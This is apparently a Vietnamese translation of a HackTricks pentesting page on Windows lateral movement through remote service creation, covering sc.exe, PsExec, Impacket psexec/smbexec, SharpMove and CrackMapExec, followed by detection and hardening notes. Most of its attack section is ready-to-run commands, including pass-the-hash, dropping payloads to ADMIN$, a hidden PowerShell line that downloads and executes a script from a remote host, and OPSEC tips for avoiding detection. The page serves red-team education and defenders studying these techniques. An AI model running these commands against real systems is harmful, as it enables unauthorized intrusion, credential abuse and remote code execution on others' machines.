# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Thực thi dịch vụ từ xa (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Chúng hoạt động như thế nào

Các kỹ thuật này lợi dụng Service Control Manager (SCM) của Windows từ xa qua SMB/RPC để thực thi lệnh trên máy chủ mục tiêu. Service Control Manager Remote Protocol (SCMR) là giao diện dựa trên RPC để cấu hình và kiểm soát các dịch vụ Windows trên máy tính từ xa. Với đủ quyền, người vận hành có thể tạo hoặc cấu hình lại một dịch vụ có đường dẫn tệp nhị phân chứa lệnh, rồi khởi động dịch vụ đó để thực thi lệnh từ xa.<sup>[[5]](#references)</sup> Quy trình thông thường là:

1. Xác thực với máy mục tiêu qua SMB/RPC (TCP/445); truy cập chia sẻ ADMIN$ nếu biến thể được chọn cần đưa tệp lên đó hoặc lấy kết quả đầu ra từ đó.
2. Sao chép một tệp thực thi hoặc chỉ định dòng lệnh LOLBAS để dịch vụ chạy.
3. Tạo dịch vụ từ xa thông qua SCM (MS-SCMR qua \PIPE\svcctl), trỏ đến lệnh hoặc tệp nhị phân đó.
4. Khởi động dịch vụ để thực thi tải trọng và tùy chọn thu thập stdin/stdout qua một named pipe.
5. Dừng dịch vụ và dọn dẹp (xóa dịch vụ cùng mọi tệp nhị phân đã ghi xuống).

Requirements/prereqs:
- Quản trị viên cục bộ trên máy mục tiêu (SeCreateServicePrivilege) hoặc có quyền tạo dịch vụ rõ ràng trên máy mục tiêu.
- Có thể kết nối SMB (445) và cho phép Quản lý dịch vụ từ xa qua tường lửa của máy chủ; ADMIN$ phải khả dụng đối với các biến thể sử dụng chia sẻ này để đưa tệp lên hoặc lấy kết quả đầu ra.
- Hạn chế từ xa của UAC: với tài khoản cục bộ, việc lọc mã thông báo có thể chặn quyền quản trị qua mạng, trừ khi dùng tài khoản Administrator tích hợp sẵn hoặc đặt LocalAccountTokenFilterPolicy=1.
- Kerberos và NTLM: dùng tên máy chủ/FQDN sẽ bật Kerberos; kết nối bằng IP thường chuyển sang NTLM (và có thể bị chặn trong các môi trường được bảo mật nghiêm ngặt).

Nếu không chỉ định tài khoản dịch vụ, `CreateService` sử dụng `LocalSystem`, tài khoản có nhiều quyền cục bộ. Điều này giải thích mức độ tác động lớn khi thực thi SCM thành công. Bản thân việc này không vô hiệu hóa UAC hay Microsoft Defender: bên gọi vẫn cần quyền SCM từ xa, và các biện pháp kiểm soát điểm cuối có thể kiểm tra hoặc chặn dịch vụ hay tải trọng.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>ScExec/WinExec thủ công qua sc.exe

Phần sau trình bày cách tạo dịch vụ tối giản. Tệp thực thi của dịch vụ có thể là EXE được đưa lên máy hoặc một công cụ LOLBAS như cmd.exe hay powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Hãy dự kiến gặp lỗi hết thời gian chờ khi khởi động một EXE không phải dịch vụ; quá trình thực thi vẫn diễn ra.
- Để duy trì OPSEC tốt hơn, hãy ưu tiên các lệnh không cần tệp (cmd /c, powershell -enc) hoặc xóa các tạo tác đã ghi xuống.

Tìm các bước chi tiết hơn tại: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Công cụ và ví dụ

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe của Sysinternals

- Công cụ quản trị kinh điển dùng SMB để thả PSEXESVC.exe vào ADMIN$, cài đặt dịch vụ tạm thời (tên mặc định là PSEXESVC) và chuyển tiếp I/O qua các named pipe.
- Ví dụ cách dùng:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Bạn có thể chạy trực tiếp từ Sysinternals Live qua WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Để lại các sự kiện cài đặt/gỡ cài đặt dịch vụ (tên dịch vụ thường là PSEXESVC trừ khi dùng -r) và tạo C:\Windows\PSEXESVC.exe trong quá trình thực thi.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (tương tự PsExec)

- Sử dụng dịch vụ kiểu RemCom được nhúng sẵn. Thả một tệp nhị phân dịch vụ tạm thời (thường có tên ngẫu nhiên) qua ADMIN$, tạo dịch vụ (mặc định thường là RemComSvc) và chuyển tiếp I/O qua named pipe.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Trên Kali, các ví dụ Impacket có thể nằm trong `/usr/share/doc/python3-impacket/examples/`. Nếu không cung cấp mật khẩu, công cụ sẽ nhắc nhập mật khẩu. `-k` của Impacket yêu cầu xác thực Kerberos thay vì NTLM, thường dùng bộ nhớ đệm thông tin xác thực hiện tại hoặc thông tin xác thực được cung cấp.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Dấu vết
- Tệp EXE tạm thời trong C:\Windows\ (8 ký tự ngẫu nhiên). Tên dịch vụ mặc định là RemComSvc, trừ khi được ghi đè.

### Impacket smbexec.py (SMBExec)

- Tạo một dịch vụ tạm thời khởi chạy cmd.exe và dùng named pipe cho I/O. Nhìn chung, công cụ tránh thả toàn bộ payload EXE; việc thực thi lệnh có tính tương tác bán phần.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral và SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) triển khai một số phương thức di chuyển ngang, bao gồm thực thi dựa trên dịch vụ.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) hỗ trợ thực thi từ xa có xác thực thông qua SCM và một số cơ chế Windows khác, bao gồm sửa đổi/tạo dịch vụ.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Bạn cũng có thể dùng CrackMapExec để thực thi qua các backend khác nhau (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec với SharpMove

Thao tác SCM tạo một dịch vụ có tên `WindowsDebug` và trỏ dịch vụ đó đến một payload đã có trên máy chủ từ xa.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, phát hiện và dấu vết

Các dấu vết điển hình trên máy chủ/mạng khi dùng kỹ thuật tương tự PsExec:
- Các sự kiện Security 4624 (Logon Type 3) và 4672 (Special Privileges) trên máy đích dành cho tài khoản quản trị được sử dụng.
- Các sự kiện Security 5140/5145 File Share và File Share Detailed cho thấy quyền truy cập ADMIN$ và việc tạo/ghi các tệp nhị phân dịch vụ (ví dụ: PSEXESVC.exe hoặc tệp .exe ngẫu nhiên dài 8 ký tự).
- **System** 7045 từ Service Control Manager khi cài đặt dịch vụ trên máy đích: tên như PSEXESVC, RemComSvc hoặc tên tùy chỉnh (`-r` / `-service-name`). Điều này chứng minh một dịch vụ đã được cài đặt, chứ không chứng minh image của dịch vụ đã chạy. Đối chiếu dấu thời gian và đường dẫn hình ảnh của nó với các sự kiện tiến trình hoặc mục tìm nạp trước hình ảnh dịch vụ tương ứng, nếu có.<sup>[[4]](#references)</sup>
- Sysmon 1 (Tạo tiến trình) cho services.exe hoặc hình ảnh dịch vụ, 3 (Kết nối mạng), 11 (Tạo tệp) trong C:\Windows\, 17/18 (Tạo/Kết nối đường ống) cho các đường ống như \\.\pipe\psexesvc, \\.\pipe\remcom_*, hoặc các tên tương đương được tạo ngẫu nhiên.
- Hiện vật sổ đăng ký cho EULA của Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 trên máy của người vận hành (nếu không bị loại bỏ).

Ý tưởng săn tìm
- Cảnh báo khi cài đặt dịch vụ có ImagePath chứa cmd.exe /c, powershell.exe hoặc vị trí TEMP.
- Tìm các lần tạo tiến trình có ParentImage là C:\Windows\PSEXESVC.exe hoặc các tiến trình con của services.exe chạy dưới quyền LOCAL SYSTEM và thực thi shell.
- Đánh dấu các đường ống có tên kết thúc bằng -stdin/-stdout/-stderr hoặc tên đường ống nhân bản PsExec phổ biến.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Khắc phục các lỗi thường gặp
- Bị từ chối truy cập (5) khi tạo dịch vụ: thực tế không phải quản trị viên cục bộ, bị hạn chế UAC từ xa đối với tài khoản cục bộ hoặc có tính năng bảo vệ chống can thiệp của EDR trên đường dẫn tệp nhị phân dịch vụ.
- `The network path was not found (53)` hoặc không thể kết nối với ADMIN$: tường lửa chặn SMB/RPC hoặc các chia sẻ quản trị bị tắt.
- Kerberos không hoạt động nhưng NTLM bị chặn: kết nối bằng tên máy chủ/FQDN (không dùng IP), bảo đảm có SPN phù hợp hoặc cung cấp -k/-no-pass cùng vé khi dùng Impacket.
- Dịch vụ khởi động quá thời gian chờ nhưng tải trọng vẫn chạy: đây là điều có thể dự đoán nếu tệp nhị phân không phải dịch vụ thực; ghi đầu ra vào tệp hoặc dùng smbexec để có I/O trực tiếp.

## <span class="translation-source-anchor" id="hardening-notes"></span>Ghi chú về tăng cường bảo mật
- Windows 11 24H2 và Windows Server 2025 yêu cầu ký SMB theo mặc định cho các kết nối đi (và kết nối đến trên Windows 11). Điều này không làm gián đoạn việc sử dụng PsExec hợp lệ với thông tin xác thực hợp lệ, nhưng ngăn chặn hành vi lạm dụng chuyển tiếp SMB không ký và có thể ảnh hưởng đến các thiết bị không hỗ trợ ký.<sup>[[2]](#references)</sup>
- Tính năng chặn NTLM mới trên máy khách SMB (Windows 11 24H2/Server 2025) có thể ngăn việc chuyển dự phòng sang NTLM khi kết nối bằng IP hoặc tới máy chủ không dùng Kerberos. Trong môi trường được tăng cường bảo mật, tính năng này sẽ làm gián đoạn PsExec/SMBExec dựa trên NTLM; hãy dùng Kerberos (tên máy chủ/FQDN) hoặc cấu hình ngoại lệ nếu thực sự cần.<sup>[[2]](#references)</sup>
- Nguyên tắc đặc quyền tối thiểu: giảm số thành viên thuộc nhóm quản trị viên cục bộ, ưu tiên quyền Quản trị vừa đủ/đúng lúc (Just-in-Time/Just-Enough Admin), áp dụng LAPS và giám sát/cảnh báo các lần cài đặt dịch vụ 7045.

## <span class="translation-source-anchor" id="see-also"></span>Xem thêm

- Thực thi từ xa dựa trên WMI (thường ít dùng tệp hơn):

{{#ref}}
./wmiexec.md
{{#endref}}

- Thực thi từ xa dựa trên WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [PsExec - Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Tăng cường bảo mật SMB trong Windows Server 2025 và Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Dùng thông tin xác thực để chiếm quyền các máy Windows - Phần 2 (PSExec và Dịch vụ)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Khắc phục sự cố khởi động lại bất ngờ bằng nhật ký sự kiện hệ thống](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Tài liệu đặc tả mở của Microsoft - Tổng quan về Giao thức từ xa của Trình quản lý điều khiển dịch vụ](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub - SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn - tài khoản LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn - hàm `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
